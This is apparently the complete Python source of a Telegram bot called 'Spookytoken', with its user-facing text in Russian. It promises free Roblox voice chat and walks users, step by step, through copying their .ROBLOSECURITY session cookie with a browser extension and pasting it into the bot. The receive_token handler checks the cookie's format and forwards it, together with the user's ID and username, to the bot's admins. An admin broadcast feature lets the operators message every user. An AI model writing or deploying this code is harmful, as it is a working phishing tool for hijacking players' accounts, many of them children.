import asyncio
import logging
import sqlite3
from contextlib import closing

from aiogram import Bot, Dispatcher, Router, F
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import CommandStart, Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import (
    Message, CallbackQuery,
    InlineKeyboardMarkup, InlineKeyboardButton,
)

from config import BOT_TOKEN, ADMIN_IDS

logging.basicConfig(level=logging.INFO)

router = Router()
DB_PATH = "spookytoken.db"

# ---------- БД ----------
def db():
    conn = sqlite3.connect(DB_PATH)
    conn.execute(
        "CREATE TABLE IF NOT EXISTS users ("
        "user_id INTEGER PRIMARY KEY, username TEXT, first_name TEXT)"
    )
    return conn

def save_user(message: Message):
    with closing(db()) as conn:
        conn.execute(
            "INSERT OR REPLACE INTO users(user_id, username, first_name) VALUES (?,?,?)",
            (message.from_user.id, message.from_user.username, message.from_user.first_name),
        )
        conn.commit()

def all_users():
    with closing(db()) as conn:
        return [r[0] for r in conn.execute("SELECT user_id FROM users")]

# ---------- FSM ----------
class TokenForm(StatesGroup):
    waiting_token = State()

class BroadcastForm(StatesGroup):
    waiting_text = State()

# ---------- Клавиатуры ----------
def start_kb():
    return InlineKeyboardMarkup(inline_keyboard=[[
        InlineKeyboardButton(text="🎧 Получить Войс чат", callback_data="get_voice")
    ]])

def voice_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📤 Отправить токен", callback_data="send_token")],
        [InlineKeyboardButton(text="⬅️ Назад", callback_data="back_start")],
    ])

def admin_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="📢 Рассылка", callback_data="admin_broadcast")],
        [InlineKeyboardButton(text="📊 Статистика", callback_data="admin_stats")],
    ])

# ---------- Тексты ----------
START_TEXT = (
    "👻 <b>Добро пожаловать в Spookytoken!</b>\n\n"
    "🎧 Здесь вы можете получить <b>Войс-чат</b> и <b>Текстовый чат</b> для Roblox.\n"
    "✨ Всё максимально просто — <i>без паролей, логинов и лишних действий</i>.\n\n"
    "👇 Нажмите кнопку ниже, чтобы узнать, как это сделать."
)

VOICE_TEXT = (
    "🎧 <b>Получение Войс-чата</b>\n\n"
    "📋 <b>ЧТО ПОНАДОБИТСЯ:</b>\n"
    "• 🌐 Браузер <b>Firefox</b>\n"
    "• 🎮 Аккаунт <b>Roblox</b> (залогиненный)\n"
    "• 🧩 Расширение <b>Cookie-Editor</b>\n"
    "• 🤖 Telegram-бот <b>Spookytoken</b>\n\n"
    "━━━━━━━━━━━━━━━\n"
    "🔹 <b>ШАГ 1. УСТАНОВКА</b>\n"
    "1️⃣ Скачайте и установите браузер <b>Mozilla Firefox</b> (если его нет).\n"
    "2️⃣ Перейдите на сайт <b>addons.mozilla.org</b> (официальный магазин дополнений Firefox).\n"
    "3️⃣ Найдите расширение <b>Cookie-Editor</b> и нажмите «Добавить в Firefox».\n\n"
    "🔹 <b>ШАГ 2. ВХОД В ИГРУ (ВАЖНО!)</b>\n"
    "1️⃣ Откройте сайт <b>roblox.com</b> и войдите в свой аккаунт.\n"
    "2️⃣ Зайдите в <b>любой популярный плейс</b> (например, Adopt Me, Brookhaven или любой другой).\n"
    "3️⃣ Проведите в игре <b>1–2 минуты</b>. Это нужно для того, чтобы сессия обновилась и токен был максимально «свежим» и безопасным.\n\n"
    "🔹 <b>ШАГ 3. КОПИРУЕМ КУКИ</b>\n"
    "1️⃣ Не выходя из игры, нажмите на иконку расширения <b>Cookie-Editor</b> в правом верхнем углу.\n"
    "2️⃣ В открывшемся списке найдите строку <b>.ROBLOSECURITY</b>.\n"
    "3️⃣ Нажмите на неё, чтобы раскрыть, и скопируйте значение <b>целиком</b> (оно начинается с <i>_|WARNING:-DO-NOT-SHARE-THIS...</i>).\n\n"
    "⚠️ <i>Внимание: нужен именно токен .ROBLOSECURITY, не перепутайте с другими!</i>\n\n"
    "🔹 <b>ШАГ 4. ОТПРАВКА</b>\n"
    "1️⃣ Вернитесь в этого бота.\n"
    "2️⃣ Нажмите кнопку «Отправить токен» ниже и вставьте скопированное значение.\n"
    "3️⃣ Ожидайте подтверждения и подождите <b>24 часа</b> — мы обработаем ваш токен.\n\n"
    "👇 Готовы? Нажимайте кнопку!"
)

# ---------- Хендлеры ----------
@router.message(CommandStart())
async def cmd_start(message: Message, state: FSMContext):
    await state.clear()
    save_user(message)
    await message.answer(START_TEXT, reply_markup=start_kb())

@router.callback_query(F.data == "get_voice")
async def cb_get_voice(call: CallbackQuery):
    await call.message.edit_text(VOICE_TEXT, reply_markup=voice_kb())
    await call.answer()

@router.callback_query(F.data == "back_start")
async def cb_back(call: CallbackQuery):
    await call.message.edit_text(START_TEXT, reply_markup=start_kb())
    await call.answer()

@router.callback_query(F.data == "send_token")
async def cb_send_token(call: CallbackQuery, state: FSMContext):
    await state.set_state(TokenForm.waiting_token)
    await call.message.answer(
        "📤 Отправьте значение <b>.ROBLOSECURITY</b> одним сообщением.\n"
        "⚠️ Никому, кроме этого бота, токен не отправляйте."
    )
    await call.answer()

@router.message(TokenForm.waiting_token, F.text)
async def receive_token(message: Message, state: FSMContext, bot: Bot):
    token = message.text.strip()
    
    # Проверка на то, что это действительно токен Roblox
    if not token.startswith("_|WARNING"):
        await message.answer(
            "❌ <b>Это не похоже на токен!</b>\n\n"
            "Убедитесь, что вы скопировали значение <b>.ROBLOSECURITY</b> целиком. "
            "Оно должно начинаться с <code>_|WARNING</code>.\n\n"
            "Попробуйте ещё раз."
        )
        return # не сбрасываем состояние, чтобы человек мог сразу вставить правильный токен

    await state.clear()
    save_user(message)

    # пересылаем всем админам
    for admin_id in ADMIN_IDS:
        try:
            await bot.send_message(
                admin_id,
                "🔑 <b>Новый токен</b>\n\n"
                f"👤 Пользователь: <code>{message.from_user.id}</code> "
                f"(@{message.from_user.username or '—'})\n"
                f"📅 {message.date}\n\n"
                f"<b>Токен:</b>\n<code>{token}</code>",
            )
        except Exception as e:
            logging.warning("Не смог отправить админу %s: %s", admin_id, e)

    await message.answer(
        "✅ <b>Токен принят!</b>\n\n"
        "⏳ Ожидайте <b>24 часа</b> — мы обработаем ваш токен.\n"
        "🙏 Спасибо за доверие!"
    )

# ---------- Админка ----------
@router.message(Command("admin"))
async def cmd_admin(message: Message):
    if message.from_user.id not in ADMIN_IDS:
        await message.answer("⛔️ Нет доступа.")
        return
    await message.answer("🛠 <b>Админ-панель Spookytoken</b>", reply_markup=admin_kb())

@router.callback_query(F.data == "admin_stats")
async def cb_stats(call: CallbackQuery):
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Нет доступа", show_alert=True)
        return
    users = all_users()
    await call.message.answer(f"📊 Пользователей в базе: <b>{len(users)}</b>")
    await call.answer()

@router.callback_query(F.data == "admin_broadcast")
async def cb_broadcast(call: CallbackQuery, state: FSMContext):
    if call.from_user.id not in ADMIN_IDS:
        await call.answer("Нет доступа", show_alert=True)
        return
    await state.set_state(BroadcastForm.waiting_text)
    await call.message.answer("📢 Отправьте текст рассылки одним сообщением.")
    await call.answer()

@router.message(BroadcastForm.waiting_text, F.text)
async def do_broadcast(message: Message, state: FSMContext, bot: Bot):
    if message.from_user.id not in ADMIN_IDS:
        return
    await state.clear()
    text = message.text
    ok, fail = 0, 0
    for uid in all_users():
        try:
            await bot.send_message(uid, text)
            ok += 1
        except Exception:
            fail += 1
        await asyncio.sleep(0.05)  # анти-флуд
    await message.answer(f"✅ Рассылка завершена.\nУспешно: <b>{ok}</b>\nОшибок: <b>{fail}</b>")

# ---------- Запуск ----------
async def main():
    bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    dp = Dispatcher()
    dp.include_router(router)
    
    # Удаляем старый вебхук, чтобы избежать конфликта
    await bot.delete_webhook(drop_pending_updates=True)
    
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
